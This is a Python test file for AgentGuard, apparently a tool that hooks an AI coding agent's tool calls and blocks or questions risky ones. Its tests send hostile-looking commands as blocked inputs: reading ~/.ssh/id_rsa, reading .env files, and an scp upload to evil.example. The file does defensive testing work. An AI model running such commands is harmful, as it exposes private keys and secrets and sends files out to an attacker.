import json
import os
import subprocess
import sys
import unittest
from pathlib import Path
from unittest import mock

from agwin import claude_hook, gateway, rules, state
from agwin.dashboard import DashboardServer
from agwin.events import read_session_events
from agwin.monitor import HOOK_CMD_RE
from _testutil import tmpdir

SCRIPT = [sys.executable, "-E", "-s", os.path.abspath(claude_hook.__file__)]


def run_hook(args, tool, tool_input, cwd, project=None):
    env = dict(os.environ, HTTP_PROXY="http://127.0.0.1:9")
    env.pop("CLAUDE_PROJECT_DIR", None)
    if project:
        env["CLAUDE_PROJECT_DIR"] = str(project)
    event = {"hook_event_name": "PreToolUse", "tool_name": tool, "tool_input": tool_input, "cwd": str(cwd)}
    return subprocess.run(SCRIPT + args, input=json.dumps(event).encode(), capture_output=True, env=env, timeout=30)


class HookTests(unittest.TestCase):
    def _server(self, td, mode):
        home = Path(td) / "state"
        project = Path(td) / "project"
        project.mkdir()
        meta = {"id": "s1", "mode": mode, "project": None if mode == "guard" else str(project)}
        state.write_json(state.session_file(home, "s1"), meta)
        srv = DashboardServer(home, "s1", 0).start()
        self.addCleanup(srv.stop)
        state.write_active(home, {"session": "s1", "pid": os.getpid(), "url": srv.view_url})
        return home, project, srv

    def test_run_mode_blocks_and_allows(self):
        with tmpdir() as td:
            home, project, srv = self._server(td, "run")
            bad = run_hook([srv.url], "Bash", {"command": "cat ~/.ssh/id_rsa"}, project)
            self.assertEqual(bad.returncode, 2)
            self.assertIn(b"AgentGuard blocked", bad.stderr)
            self.assertEqual(run_hook([srv.url], "Read", {"file_path": str(project / ".env")}, project).returncode, 2)
            self.assertEqual(run_hook([srv.url], "Glob", {"pattern": "**/.env"}, project).returncode, 2)
            ok = run_hook([srv.url], "Bash", {"command": "echo hello"}, project)
            self.assertEqual((ok.returncode, ok.stdout), (0, b""))
            self.assertTrue(any(e["decision"] == "blocked" for e in read_session_events(home, "s1")))

    def test_run_mode_stops_the_call_when_gate_is_gone(self):
        with tmpdir() as td:
            r = run_hook(["http://127.0.0.1:9"], "Bash", {"command": "echo hello"}, td)
            self.assertEqual(r.returncode, 2)

    def test_device_mode(self):
        with tmpdir() as td:
            home, project, srv = self._server(td, "guard")
            dev = ["--device", str(home)]
            sub = project / "sub"
            sub.mkdir()
            inside = run_hook(dev, "Write", {"file_path": str(project / "a.py"), "content": "x"}, sub, project)
            self.assertEqual((inside.returncode, inside.stdout), (0, b""))
            out = run_hook(dev, "Write", {"file_path": str(Path(td) / "b.py"), "content": "x"}, project, project)
            self.assertEqual(json.loads(out.stdout)["hookSpecificOutput"]["permissionDecision"], "ask")
            web = run_hook(dev, "WebFetch", {"url": "https://example.com/"}, project)
            self.assertEqual(json.loads(web.stdout)["hookSpecificOutput"]["permissionDecision"], "ask")
            self.assertEqual(run_hook(dev, "Bash", {"command": "cat ~/.ssh/id_rsa"}, project).returncode, 2)
            (home / "guard.paused").write_text("")
            self.assertEqual(run_hook(dev, "Bash", {"command": "cat ~/.ssh/id_rsa"}, project).returncode, 0)

    def test_device_mode_without_guard_does_not_lock_claude(self):
        with tmpdir() as td:
            r = run_hook(["--device", str(td)], "Bash", {"command": "echo hi"}, td)
            self.assertEqual((r.returncode, r.stdout), (0, b""))

    @unittest.skipUnless(os.name == "nt", "Windows only")
    def test_dead_guard_is_started_again(self):
        import winreg
        with tmpdir() as td:
            user, prog = Path(td) / "user", Path(td) / "prog"
            home = user / ".agentguard-win"
            home.mkdir(parents=True)
            prog.mkdir()
            (prog / "AgentGuard.exe").write_text("")
            env = {k: v for k, v in os.environ.items() if k != "AG_HOME"}
            line = '"%s" guard --quiet' % (prog / "AgentGuard.exe")

            def start(args, **_kw):  # what the real program does: open the gate
                _home, _project, srv = self._server_at(home)
                self.addCleanup(srv.stop)
            with mock.patch.dict(os.environ, dict(env, USERPROFILE=str(user)), clear=True), \
                    mock.patch.object(sys, "frozen", True, create=True), \
                    mock.patch.object(sys, "executable", str(prog / "ag.exe")), \
                    mock.patch.object(winreg, "QueryValueEx", return_value=(line, 1)) as value, \
                    mock.patch.object(winreg, "OpenKey"), \
                    mock.patch.object(subprocess, "Popen", side_effect=start) as popen:
                state.write_active(home, {"session": "old", "pid": 1, "url": "http://127.0.0.1:9/?t=x"})
                state.write_json(state.session_file(home, "old"), {"id": "old", "mode": "guard"})
                url = claude_hook.running_gate(str(home))
                self.assertTrue(claude_hook._answers(url))
                self.assertEqual(claude_hook.running_gate(str(home)), url)
                self.assertEqual(popen.call_count, 1)
                value.return_value = ("something else", 1)  # uninstalled: stays off
                (home / "restart.stamp").unlink()
                self.assertIsNone(claude_hook.revive_guard(str(home)))
                self.assertEqual(popen.call_count, 1)

    def _server_at(self, home):
        state.write_json(state.session_file(home, "s2"), {"id": "s2", "mode": "guard", "project": None})
        srv = DashboardServer(home, "s2", 0).start()
        state.write_active(home, {"session": "s2", "pid": os.getpid(), "url": srv.view_url})
        return home, None, srv

    def test_settings_file_keeps_everything_else(self):
        with tmpdir() as td, mock.patch.dict(os.environ, CLAUDE_CONFIG_DIR=str(td)):
            f = Path(td) / "settings.json"
            mine = {"model": "opus", "hooks": {"PreToolUse": [{"matcher": "Bash", "hooks": [
                {"type": "command", "command": "my-check"}]}], "Stop": []}}
            f.write_text(json.dumps(mine), encoding="utf-8")
            claude_hook.set_device_hook(claude_hook.program(), "H")
            claude_hook.set_device_hook(claude_hook.program(), "H")
            data = json.loads(f.read_text(encoding="utf-8"))
            self.assertEqual(len(data["hooks"]["PreToolUse"]), 2)
            self.assertEqual(data["model"], "opus")
            claude_hook.set_device_hook(None, None)
            self.assertEqual(json.loads(f.read_text(encoding="utf-8")), mine)
            f.write_text("{broken", encoding="utf-8")
            with self.assertRaises(ValueError):
                claude_hook.set_device_hook(claude_hook.program(), "H")
            self.assertEqual(f.read_text(encoding="utf-8"), "{broken")

    def test_hook_process_is_recognised_in_monitor(self):
        for tail in (["http://127.0.0.1:8787"], ["--device", "C:\\Users\\A B\\.agentguard-win"]):
            self.assertRegex(subprocess.list2cmdline(SCRIPT + tail), HOOK_CMD_RE)
        self.assertNotRegex("evil.exe claude_hook.py http://127.0.0.1:1", HOOK_CMD_RE)

    def test_everyday_commands_are_not_blocked(self):
        for cmd in ('git commit -m "x\n\nCo-Authored-By: Claude <noreply@anthropic.com>"',
                    "git clone https://github.com/a/b", "npm install", "python -m pytest -q",
                    "pip install flask", "git push origin main"):
            self.assertEqual(rules.check_command(cmd).decision, "allow", cmd)
        self.assertEqual(rules.check_command("scp a.txt me@evil.example:/x").decision, "block")

    def test_user_flags_that_disable_the_hook_are_refused(self):
        with self.assertRaises(ValueError):
            claude_hook.hook_command(["claude", "--bare"], "f")


if __name__ == "__main__":
    unittest.main()
